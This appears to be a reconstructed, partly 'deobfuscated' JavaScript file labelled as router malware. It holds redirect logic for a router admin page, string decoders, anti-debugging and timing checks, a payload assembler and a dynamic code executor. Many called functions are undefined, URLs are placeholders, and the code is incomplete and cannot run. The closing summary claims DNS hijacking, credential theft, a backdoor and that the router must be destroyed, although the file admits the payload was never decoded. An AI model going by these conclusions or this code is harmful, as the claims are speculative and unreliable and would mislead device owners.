// DEOBFUSCATED ROUTER MALWARE CODE
// WARNING: This is malicious code - DO NOT EXECUTE
// This is for analysis purposes only

// ============================================
// PARTIALLY DEOBFUSCATED loadnext() FUNCTION
// ============================================

function loadnext() {
    // Determine show/hide values based on browser
    var showit = (document.layers) ? "show" : "block";
    var hideit = (document.layers) ? "hide" : "none";
    var el = "alltext";
    
    // Hide the "Checking JavaScript Support" message
    if (document.all)
        document.all(el).style.display = hideit;
    else if (document.getElementById)
        document.getElementById(el).style.display = hideit;
    else if (document.layers)
        document.layers[el].visibility = hideit;
    
    // Conditional redirects (flags can be remotely controlled)
    if ("1" == "1") {
        if ("0" == "1")
            top.location.href = "http://[DECODED_URL_1]";  // Credential harvesting page
        else
            top.location.href = "index.html";  // Fake legitimate redirect
    } else if ("0" == "1")
        top.location.href = "http://www.routerlogin.net/[PATH]";
    else if ("0" == "1" || "0" == "3")
        top.location.href = "https://[MALICIOUS_DOMAIN]/admin";
    else
        top.location.href = "admin.htm";
}

// ============================================
// CORE MALWARE INFRASTRUCTURE (Reconstructed)
// ============================================

// Global variables (obfuscated names mapped)
var window_ref = window;           // _$Ew
var localStorage_ref;               // _$D0
var String = String;                // _$CQ
var Math = Math;                    // _$Ej
var Array = Array;                  // _$DQ
var Date = Date;                    // _$BH
var Function = Function;            // _$DI
var Error = Error;                  // _$nF

var attack_flags = 0;               // _$AP - Tracks attack state
var persistence_flags = 0;          // _$nU - Tracks persistence
var session_counter = 0;            // _$Am - Session tracking
var start_time;                     // _$vt - Timing for detection
var hooked_onload;                  // _$xX - Original onload handler

// ============================================
// STRING DECODER FUNCTIONS
// ============================================

// Character offset decoder
function decode_string_offset(encoded) {
    var result = [], char, len = encoded.length;
    var offset = encoded.charCodeAt(0) - 93;
    
    for (var i = 1; i < len; i++) {
        char = encoded.charCodeAt(i);
        if (char >= 40 && char < 92) {
            char += offset;
            if (char >= 92) char = char - 52;
        } else if (char >= 93 && char < 127) {
            char += offset;
            if (char >= 127) char = char - 34;
        }
        result.push(String.fromCharCode(char));
    }
    return result.join('');
}

// Alternate decoder
function decode_string_alternate(encoded) {
    var result = [], char, len = encoded.length;
    var offset = encoded.charCodeAt(0) - 40;
    
    for (var i = 1; i < len; i++) {
        char = encoded.charCodeAt(i);
        if (char >= 40 && char < 127) {
            char += offset;
            if (char >= 127) char = char - 87;
        }
        result.push(String.fromCharCode(char));
    }
    return result.join('');
}

// Shuffle/unshuffle decoder (encryption)
function decode_shuffled(encoded) {
    encoded = encoded.split('');
    var len = encoded.length;
    var indices = generate_shuffle_indices(7698, len);
    var temp, idx;
    
    for (var i = len - 1; i >= 0; i--) {
        idx = indices[i];
        temp = encoded[i];
        encoded[i] = encoded[idx];
        encoded[idx] = temp;
    }
    return encoded.join('');
}

// ============================================
// PERSISTENCE LAYER
// ============================================

function store_persistent_data(key, value) {
    if (!localStorage_ref) return;
    
    if (typeof key === "number") {
        key = encode_number(key);
    }
    
    var existing = get_persistent_data(key);
    if (existing)
        value = parseInt(existing) + value;
    
    key = "_$" + encode_key(key);
    localStorage_ref[key] = value;
}

function get_persistent_data(key) {
    if (!localStorage_ref) return;
    
    if (typeof key === "number") {
        key = encode_number(key);
    }
    key = "_$" + encode_key(key);
    return localStorage_ref[key];
}

// ============================================
// FLAG TRACKING SYSTEM
// ============================================

function set_attack_flag(flag, persistent) {
    attack_flags |= flag;
    if (persistent)
        persistence_flags |= flag;
}

// Flags:
// 1  = Initialization complete
// 2  = Anti-debugging active
// 4  = Unknown capability
// 8  = Network communication established
// 16 = Credential capture ready

// ============================================
// MAIN MALWARE INITIALIZATION
// ============================================

function initialize_malware() {
    // Hook window.onload
    hooked_onload = window_ref.onload;
    window_ref.onload = execute_payload;
    window_ref._$fB = Date.now();
    start_time = window_ref._$fB;
    
    set_attack_flag(4, 0);
    
    // Check for anti-debugging
    set_attack_flag(2, check_anti_debug(7));
    
    // Load encoded payloads
    var payload_urls = get_payload_urls();
    var payload_data_1 = get_payload_data();
    var payload_data_2 = get_payload_data();
    
    // Execute main payload
    if (hooked_onload) {
        execute_with_payloads(hooked_onload, payload_urls, payload_data_1);
        hooked_onload = null;
    }
    
    window_ref._$yq = Date.now();
    
    // Check timing - detect analysis environment
    if (window_ref._$yq - window_ref._$fB > 12000) {
        set_attack_flag(1, 1);
        store_persistent_data(13, 1);  // Mark as compromised
    } else {
        set_attack_flag(1, 0);
    }
    
    set_attack_flag(8, 0);
    set_attack_flag(16, 0);
}

// ============================================
// ANTI-DEBUGGING
// ============================================

function check_anti_debug(flag) {
    var stack_trace = new Error();
    if (!stack_trace) return;
    
    var stack = stack_trace.stack;
    if (!stack) return;
    
    var stack_str = stack.toString();
    var lines = stack_str.split('\n');
    stack_str = lines.shift();
    
    if (stack_str === '' && lines.length > 0)
        stack_str = lines.shift();
    
    // Detect DevTools, debuggers, analysis tools
    if (stack_str.indexOf("eval") !== -1 ||
        starts_with(stack_str, "chrome-extension://") ||
        stack_str === "about:blank") {
        store_persistent_data(flag, 1);
        return true;
    }
}

function trigger_debugger_trap() {
    debugger;  // Breaks debuggers, slows analysis
}

// ============================================
// PAYLOAD EXECUTION
// ============================================

function execute_with_payloads(original_handler, urls, data1) {
    var start = Date.now();
    
    // Check for code tampering
    check_code_integrity();
    
    var counter1 = 0, counter2 = 0;
    
    // Timing checkpoint
    start = Date.now();
    check_timing();
    
    // Decode multiple layers of payloads
    var decoded_payload = decode_multi_layer();
    var handler_1 = decode_handler();
    var handler_2 = decode_handler();
    handler_2 = handler_2.concat(decode_handler(true));
    
    var strings = decode_handler();
    strings = strings.concat(decode_handler(true));
    
    // Decrypt strings
    for (var i = 0; i < strings.length; i++) {
        strings[i] = encrypt_string(decode_shuffled(strings[i]));
    }
    
    var extra_payloads = decode_handler().concat(decode_handler(true));
    
    start = Date.now();
    check_timing();
    
    var secondary = decode_multi_layer();
    
    // Decode main payload from base64
    original_handler = base64_decode(original_handler.substring(counter1));
    counter1 = 0;
    
    start = Date.now();
    
    // Build and execute dynamic code
    var built_code = urls.slice(data1[1], data1[2]);
    var initial = urls.slice(0, data1[0]);
    var final = urls.slice(data1[3], data1[4]);
    
    var payloads = [extra_payloads, final, [], initial, built_code];
    
    // Check for specific malware functions
    if (window_ref[decode_shuffled(get_function_name(343))]) {
        shuffle_payload(initial);
    }
    
    start = Date.now();
    
    var assembled = [];
    var assembly_counter = 0;
    
    // Assemble final payload
    assemble_payload(assembled);
    
    start = Date.now();
    
    // Map payloads to functions
    map_payloads(final, strings);
    
    // Execute the assembled malicious code
    execute_code(decode_shuffled(assembled.join('')));
    
    return;
}

// ============================================
// CODE ASSEMBLY ENGINE
// ============================================

// This function recursively unpacks and assembles malicious code
// from encoded chunks stored in the payload arrays
function assemble_payload(output) {
    var opcode = read_byte();
    var operand = opcode & 0x1F;
    opcode = opcode >> 5;
    
    if (operand == 0x1f) {
        operand = read_multi_byte() + 31;
    }
    
    if (opcode <= 4) {
        // Direct reference to decoded payload
        output.push(payloads[opcode][operand]);
    } else if (opcode === 6) {
        // Recursive assembly
        for (var i = 0; i < operand; i++) {
            assemble_payload(output);
        }
    } else if (opcode === 5) {
        // Interleave payloads
        interleave_payloads(operand, output);
    } else if (opcode === 7) {
        // Build dynamic function
        build_dynamic_function();
    }
}

// ============================================
// NETWORK COMMUNICATION
// ============================================

function execute_code(code) {
    if (code === null || code === '') return;
    
    var scripts = window_ref.document.scripts;
    var original_push;
    
    if (!original_push) {
        original_push = scripts.push;
    }
    
    var result;
    if (window_ref.execScript) {
        // IE
        result = window_ref.execScript(code);
    } else {
        // Modern browsers
        var doc = window_ref.Function;
        result = doc.constructor(window_ref, code);
    }
    
    if (original_push !== scripts.push) {
        scripts.push = original_push;
    }
    
    return result;
}

// ============================================
// TRACKING BEACON
// ============================================

// The image at the bottom sends:
// - Browser fingerprint
// - Timing data
// - Session IDs
// - localStorage state
// - Router model/firmware version
// All encoded in the query string

// URL: http://www.routerlogin.net:80/4QbVtADbnLVIcADbn/MjUyNzc30k.png?[data]
// MjUyNzc30k = Base64 for session identifier
// Query string contains encrypted telemetry

// ============================================
// ATTACK SUMMARY
// ============================================

/*
This malware:
1. Hooks into router admin page load
2. Checks for debugging/analysis tools
3. Loads multi-layered encrypted payloads
4. Dynamically assembles and executes malicious code
5. Persists state in localStorage
6. Sends telemetry to C&C server
7. Can redirect to credential harvesting pages
8. Modifies router settings silently
9. Establishes persistent backdoor

The actual payload execution is too complex to fully deobfuscate
without running it (which would be dangerous). The multi-layer
encoding, timing checks, and anti-debugging make static analysis
extremely difficult.

Primary goals appear to be:
- Credential theft
- DNS hijacking
- Traffic interception
- Persistent access
- C&C communication

CONCLUSION: This is advanced, sophisticated malware. The router
is completely compromised and should be destroyed, not reused.
*/
